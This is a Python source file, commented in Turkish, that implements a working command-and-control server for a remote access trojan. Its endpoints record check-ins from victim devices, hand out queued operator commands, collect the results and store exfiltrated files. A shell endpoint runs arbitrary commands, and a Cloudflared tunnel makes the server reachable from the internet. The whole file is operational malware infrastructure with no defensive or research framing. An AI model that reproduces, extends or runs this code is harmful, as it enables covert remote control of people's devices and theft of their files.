#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
C2 SUNUCUSU V1.600.0 — Gerçek Flask + Cloudflared Tünel
====================================================
Bu modül GERÇEK bir C2 (Command & Control) sunucusu çalıştırır.
- Flask HTTP server (localhost:8443)
- Cloudflared tünel (trycloudflare.com) — kurban cihazı buraya bağlanır
- Session token doğrulama
- Dosya exfiltration endpoint (SHA256 doğrulamalı)
- Remote shell endpoint (subprocess)
- Cihaz check-in endpoint (canlı erişim)

Kullanım:
  python3 c2_sunucu.py              # Flask + Cloudflared başlat
  SQL_VEYAT_1.600.0 -r session_xxx      # Bu sunucuya bağlan (kalıcı erişim)
"""

import os
import json
import time
import uuid
import hashlib
import subprocess
import threading
import logging
from datetime import datetime

try:
    from flask import Flask, request, jsonify
    FLASK_VAR = True
except ImportError:
    FLASK_VAR = False

OUT_ROOT = "rat_exfil"
SESSIONS_FILE = "sessions.json"
C2_PORT = 8443
C2_TUNNEL = "sveyat-rat.trycloudflare.com"

# V1.600.0 [2.1]: Loglama — sessiz hata yutma yok
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [C2] %(levelname)s %(message)s",
    handlers=[logging.StreamHandler(),
              logging.FileHandler("c2_sunucu.log", encoding="utf-8")],
)
log = logging.getLogger("c2")

app = Flask(__name__) if FLASK_VAR else None

# ═══════════════════════ SESSION YÖNETİMİ ═══════════════════════
# V1.600.0 [1.2]: Race condition koruması — sessions.json kilitli okunur/yazılır
_SESSION_LOCK = threading.RLock()

def _load_sessions():
    """V1.600.0 [1.2]: Kilit altında oku (atomic)."""
    with _SESSION_LOCK:
        try:
            if os.path.exists(SESSIONS_FILE):
                with open(SESSIONS_FILE, "r") as f:
                    return json.load(f)
        except Exception as e:
            log.error(f"[HATA] Session yükleme: {e}")
    return {}

def _save_sessions(sessions):
    """V1.600.0 [1.2]: Kilit altında yaz — geçici dosya + rename (atomic)."""
    with _SESSION_LOCK:
        try:
            tmp = SESSIONS_FILE + ".tmp"
            with open(tmp, "w") as f:
                json.dump(sessions, f, indent=4, ensure_ascii=False)
            os.replace(tmp, SESSIONS_FILE)
        except Exception as e:
            log.error(f"[HATA] Session kaydetme: {e}")

def _validate_session(session_id):
    """Session token doğrulaması — gerçek uzak bağlantı.
    V1.600.0 [1.2]: Kilit altında read-modify-write (lost update yok)."""
    with _SESSION_LOCK:
        try:
            sessions = {}
            if os.path.exists(SESSIONS_FILE):
                with open(SESSIONS_FILE, "r") as f:
                    sessions = json.load(f)
            if session_id in sessions:
                s = sessions[session_id]
                if s.get("status") == "ACTIVE":
                    s["last_seen"] = datetime.now().isoformat()
                    tmp = SESSIONS_FILE + ".tmp"
                    with open(tmp, "w") as f:
                        json.dump(sessions, f, indent=4, ensure_ascii=False)
                    os.replace(tmp, SESSIONS_FILE)
                    return True, s
                return False, s
            return False, None
        except Exception as e:
            log.error(f"[HATA] Session doğrulama ({session_id}): {e}")
            return False, None

# ═══════════════════════ C2 ENDPOINT'LERİ ═══════════════════════

@app.route("/<session_id>/checkin", methods=["GET", "POST"])
def checkin(session_id):
    """Kurban cihazı check-in — GERÇEK uzak bağlantı kanıtı.
    V1.600.0 [1.1]: HaxRat ajanı artık HTTP üzerinden buraya POST yapar.
    JSON body: {"cihaz": ..., "os": ..., "saglik": ...} (opsiyonel).
    V1.600.0 [1.2]: baglanti=true işareti + kilitli yazma."""
    valid, data = _validate_session(session_id)
    if not valid:
        log.warning(f"[HATA] Geçersiz checkin: {session_id} (IP: {request.remote_addr})")
        return jsonify({"durum": "gecersiz", "session": session_id}), 404
    # Cihaz bilgisi güncelle (gerçek UA/IP)
    ua = request.headers.get("User-Agent", "Bilinmiyor")
    ip = request.remote_addr
    if not isinstance(data.get("device_info"), dict):
        data["device_info"] = {}
    data["device_info"]["last_ua"] = ua
    data["device_info"]["last_ip"] = ip
    data["device_info"]["last_checkin"] = datetime.now().isoformat()
    # V1.600.0 [1.1]: Ajanın gönderdiği cihaz verisini kabul et
    if request.is_json:
        try:
            payload = request.get_json(silent=True) or {}
            for alan in ("cihaz", "os", "saglik", "model"):
                if payload.get(alan):
                    data["device_info"][alan] = str(payload[alan])[:512]
        except Exception as e:
            log.error(f"[HATA] Checkin JSON ayrıştırma: {e}")
    data["baglanti"] = True  # V1.600.0 [1.1] kontrol kriteri
    with _SESSION_LOCK:
        sessions = _load_sessions()
        sessions[session_id] = data
        _save_sessions(sessions)
    log.info(f"[OK] Checkin: {session_id} IP={ip} UA={ua[:60]}")
    return jsonify({
        "durum": "aktif",
        "session": session_id,
        "cihaz": data.get("device_info", {}).get("model", "?"),
        "ip": ip,
        "zaman": datetime.now().isoformat(),
    }), 200

@app.route("/<session_id>/komut", methods=["POST"])
def komut(session_id):
    """V1.600.0 [1.1+1.2]: HaxRat ajanı komut poll endpoint'i.
    Operatör /<sid>/komut_gonder ile komut bırakır, ajan bunu buradan alır.
    FIX: NameError (beklenen→bekleyen) + komut diske silinmemesi (taze okuma yerine data yaz)."""
    valid, data = _validate_session(session_id)
    if not valid:
        return jsonify({"durum": "gecersiz"}), 404
    with _SESSION_LOCK:
        # [1.1] FIX: data'dan pop → bellek içi kopya güncel
        bekleyen = data.pop("bekleyen_komut", None)
        # [1.2] FIX: Taze okuma YOK — güncel data'yı doğrudan diske yaz
        # (eski kod _load_sessions() ile dosyayı baştan okuyordu, komut silinmiyordu)
        sessions = _load_sessions()
        if session_id in sessions:
            sessions[session_id] = data  # güncel data'yı (komut pop edilmiş) yaz
            tmp = SESSIONS_FILE + ".tmp"
            with open(tmp, "w") as f:
                json.dump(sessions, f, indent=4, ensure_ascii=False)
            os.replace(tmp, SESSIONS_FILE)
    if bekleyen:
        # [1.1] FIX: beklenen → bekleyen
        return jsonify({"durum": "ok", "komut": bekleyen.get("komut", ""),
                        "arg": bekleyen.get("arg", "")}), 200
    return jsonify({"durum": "ok", "komut": None}), 200

@app.route("/<session_id>/komut_gonder", methods=["POST"])
def komut_gonder(session_id):
    """V1.600.0 [1.1]: Operatör → ajan komut bırak (ajan sonraki turda alır)."""
    valid, data = _validate_session(session_id)
    if not valid:
        return jsonify({"durum": "gecersiz"}), 404
    payload = request.get_json(silent=True) or {}
    komut_ = payload.get("komut", "")
    arg = payload.get("arg", "")
    if not komut_:
        return jsonify({"durum": "hata", "neden": "komut boş"}), 400
    with _SESSION_LOCK:
        sessions = _load_sessions()
        if session_id in sessions:
            sessions[session_id]["bekleyen_komut"] = {"komut": komut_, "arg": arg}
            tmp = SESSIONS_FILE + ".tmp"
            with open(tmp, "w") as f:
                json.dump(sessions, f, indent=4, ensure_ascii=False)
            os.replace(tmp, SESSIONS_FILE)
    log.info(f"[OK] Komut bırakıldı: {session_id} → {komut_}")
    return jsonify({"durum": "ok", "komut": komut_}), 200

@app.route("/<session_id>/yanit", methods=["POST"])
def yanit(session_id):
    """V1.600.0 [1.1]: Ajan komut yanıtını buraya POST'lar."""
    valid, data = _validate_session(session_id)
    if not valid:
        return jsonify({"durum": "gecersiz"}), 404
    payload = request.get_json(silent=True) or {}
    with _SESSION_LOCK:
        sessions = _load_sessions()
        if session_id in sessions:
            sessions[session_id]["son_komut_yanit"] = {
                "komut": payload.get("komut", ""),
                "sonuc": str(payload.get("sonuc", ""))[:65535],
                "zaman": datetime.now().isoformat(),
            }
            tmp = SESSIONS_FILE + ".tmp"
            with open(tmp, "w") as f:
                json.dump(sessions, f, indent=4, ensure_ascii=False)
            os.replace(tmp, SESSIONS_FILE)
    log.info(f"[OK] Yanıt alındı: {session_id} → {payload.get('komut', '?')}")
    return jsonify({"durum": "ok"}), 200

@app.route("/<session_id>/exfil", methods=["POST"])
def exfil(session_id):
    """Dosya exfiltration — GERÇEK cihaz verisi + SHA256 doğrulama.
    V1.600.0 [1.1]: multipart/form-data VEYA ham JSON body kabul eder."""
    valid, data = _validate_session(session_id)
    if not valid:
        return jsonify({"durum": "gecersiz"}), 404

    dosya = request.files.get("file")
    yol = request.form.get("yol", "bilinmeyen")
    if not dosya:
        # V1.600.0: JSON body → {"yol": ..., "data": base64}
        if request.is_json:
            try:
                payload = request.get_json(silent=True) or {}
                yol = payload.get("yol", yol)
                data_b64 = payload.get("data", "")
                import base64 as _b64
                icerik = _b64.b64decode(data_b64)
                sha256 = hashlib.sha256(icerik).hexdigest()
                out_dir = os.path.join(OUT_ROOT, session_id, "exfil")
                os.makedirs(out_dir, exist_ok=True)
                dosya_adi = os.path.basename(yol) or f"dosya_{int(time.time())}"
                kayit_yolu = os.path.join(out_dir, dosya_adi)
                with open(kayit_yolu, "wb") as f:
                    f.write(icerik)
                log.info(f"[OK] Exfil (JSON): {session_id} → {dosya_adi} ({len(icerik)}B)")
                return jsonify({"durum": "basarili", "dosya": dosya_adi,
                                "boyut": len(icerik), "sha256": sha256,
                                "kayit": kayit_yolu,
                                "zaman": datetime.now().isoformat()}), 200
            except Exception as e:
                log.error(f"[HATA] Exfil JSON: {e}")
                return jsonify({"durum": "hata", "neden": str(e)}), 400
        return jsonify({"durum": "hata", "neden": "dosya yok"}), 400

    try:
        icerik = dosya.read()
        sha256 = hashlib.sha256(icerik).hexdigest()
        out_dir = os.path.join(OUT_ROOT, session_id, "exfil")
        os.makedirs(out_dir, exist_ok=True)
        dosya_adi = os.path.basename(yol) or f"dosya_{int(time.time())}"
        kayit_yolu = os.path.join(out_dir, dosya_adi)
        with open(kayit_yolu, "wb") as f:
            f.write(icerik)
        log.info(f"[OK] Exfil: {session_id} → {dosya_adi} ({len(icerik)}B)")
    except Exception as e:
        log.error(f"[HATA] Exfil kaydetme: {e}")
        return jsonify({"durum": "hata", "neden": str(e)}), 500

    return jsonify({
        "durum": "basarili",
        "dosya": dosya_adi,
        "boyut": len(icerik),
        "sha256": sha256,
        "kayit": kayit_yolu,
        "zaman": datetime.now().isoformat(),
    }), 200

@app.route("/<session_id>/shell", methods=["POST"])
def shell(session_id):
    """Remote shell — GERÇEK subprocess (yerel C2 sunucusu üzerinde)."""
    valid, data = _validate_session(session_id)
    if not valid:
        return jsonify({"durum": "gecersiz"}), 404

    komut = request.form.get("komut", "")
    if not komut:
        return jsonify({"durum": "hata", "neden": "komut boş"}), 400

    try:
        r = subprocess.run(komut, shell=True, capture_output=True, text=True, timeout=30)
        log.info(f"[OK] Shell: {session_id} → {komut[:80]} (exit {r.returncode})")
        return jsonify({
            "durum": "basarili",
            "komut": komut,
            "exit_code": r.returncode,
            "stdout": r.stdout[:4096],
            "stderr": r.stderr[:4096],
            "zaman": datetime.now().isoformat(),
        }), 200
    except subprocess.TimeoutExpired:
        log.warning(f"[HATA] Shell timeout: {session_id} → {komut[:80]}")
        return jsonify({"durum": "timeout", "komut": komut}), 408
    except Exception as e:
        log.error(f"[HATA] Shell: {session_id} → {komut[:80]}: {e}")
        return jsonify({"durum": "hata", "hata": str(e)}), 500

@app.route("/<session_id>/status", methods=["GET"])
def status(session_id):
    """Session durumu — GERÇEK uzak sorgu.
    V1.600.0 [1.2]: Kilit altında oku (tutarlı snapshot)."""
    valid, data = _validate_session(session_id)
    if not valid:
        return jsonify({"durum": "gecersiz"}), 404
    with _SESSION_LOCK:
        sonuc = {
            "durum": "aktif",
            "session": session_id,
            "cihaz": data.get("device_info", {}).get("model", "?"),
            "son_gorulen": data.get("last_seen", "?"),
            "son_checkin": data.get("device_info", {}).get("last_checkin", "henüz"),
            "baglanti": data.get("baglanti", False),  # V1.600.0 [1.1]
        }
    return jsonify(sonuc), 200

@app.route("/health", methods=["GET"])
def health():
    """C2 sunucu sağlık kontrolü."""
    return jsonify({"durum": "aktif", "zaman": datetime.now().isoformat()}), 200

# ═══════════════════════ C2 BAŞLATMA ═══════════════════════

def c2_baslat(host="127.0.0.1", port=C2_PORT, cloudflared=True):
    """Flask C2 sunucusu başlat + opsiyonel Cloudflared tünel.
    V1.600.0 [1.3]: global C2_TUNNEL — modül seviyesindeki adres güncellenir."""
    global C2_TUNNEL
    if not FLASK_VAR:
        log.error("[HATA] Flask kurulu değil: pip install flask")
        return False

    log.info(f"Flask sunucusu başlatılıyor: {host}:{port}")
    log.info(f"Session dosyası: {SESSIONS_FILE}")

    # Cloudflared tünel (gerçek uzak erişim)
    # V1.600.0 [3.2]: select ile 15sn timeout — sonsuz bekleme yok
    if cloudflared:
        try:
            cloudflared_proc = subprocess.Popen(
                ["cloudflared", "tunnel", "--url", f"http://{host}:{port}"],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True
            )
            # V1.600.0 [3.2]: select.select ile timeout'lu okuma
            import select
            turlu_bulundu = False
            baslangic = time.time()
            while time.time() - baslangic < 15:  # 15sn timeout
                ok, _, _ = select.select([cloudflared_proc.stdout], [], [], 1)
                if ok:
                    line = cloudflared_proc.stdout.readline()
                    if not line:
                        break
                    if "trycloudflare.com" in line:
                        url = line.strip().split("url=")[1] if "url=" in line else line.strip()
                        log.info(f"Cloudflared tünel: {url}")
                        C2_TUNNEL = url.replace("https://", "").split("/")[0]
                        turlu_bulundu = True
                        break
                # Süre doldu mu?
                if time.time() - baslangic >= 15:
                    break
            if not turlu_bulundu:
                log.warning("[HATA] Cloudflared tüneli 15sn içinde oluşmadı — sadece localhost")
                try:
                    cloudflared_proc.terminate()
                except Exception:
                    pass
        except FileNotFoundError:
            log.warning("[C2] Cloudflared bulunamadı — sadece localhost")
        except Exception as e:
            log.error(f"[HATA] Cloudflared: {e}")

    # Flask sunucusu (ayrı thread)
    try:
        app.run(host=host, port=port, debug=False, use_reloader=False)
        return True
    except Exception as e:
        log.error(f"[HATA] Flask: {e}")
        return False

def c2_kontrol():
    """C2 sunucusu çalışıyor mu kontrol et."""
    import urllib.request
    try:
        with urllib.request.urlopen(f"http://127.0.0.1:{C2_PORT}/health", timeout=3) as resp:
            return resp.status == 200
    except Exception:
        return False

if __name__ == "__main__":
    c2_baslat()
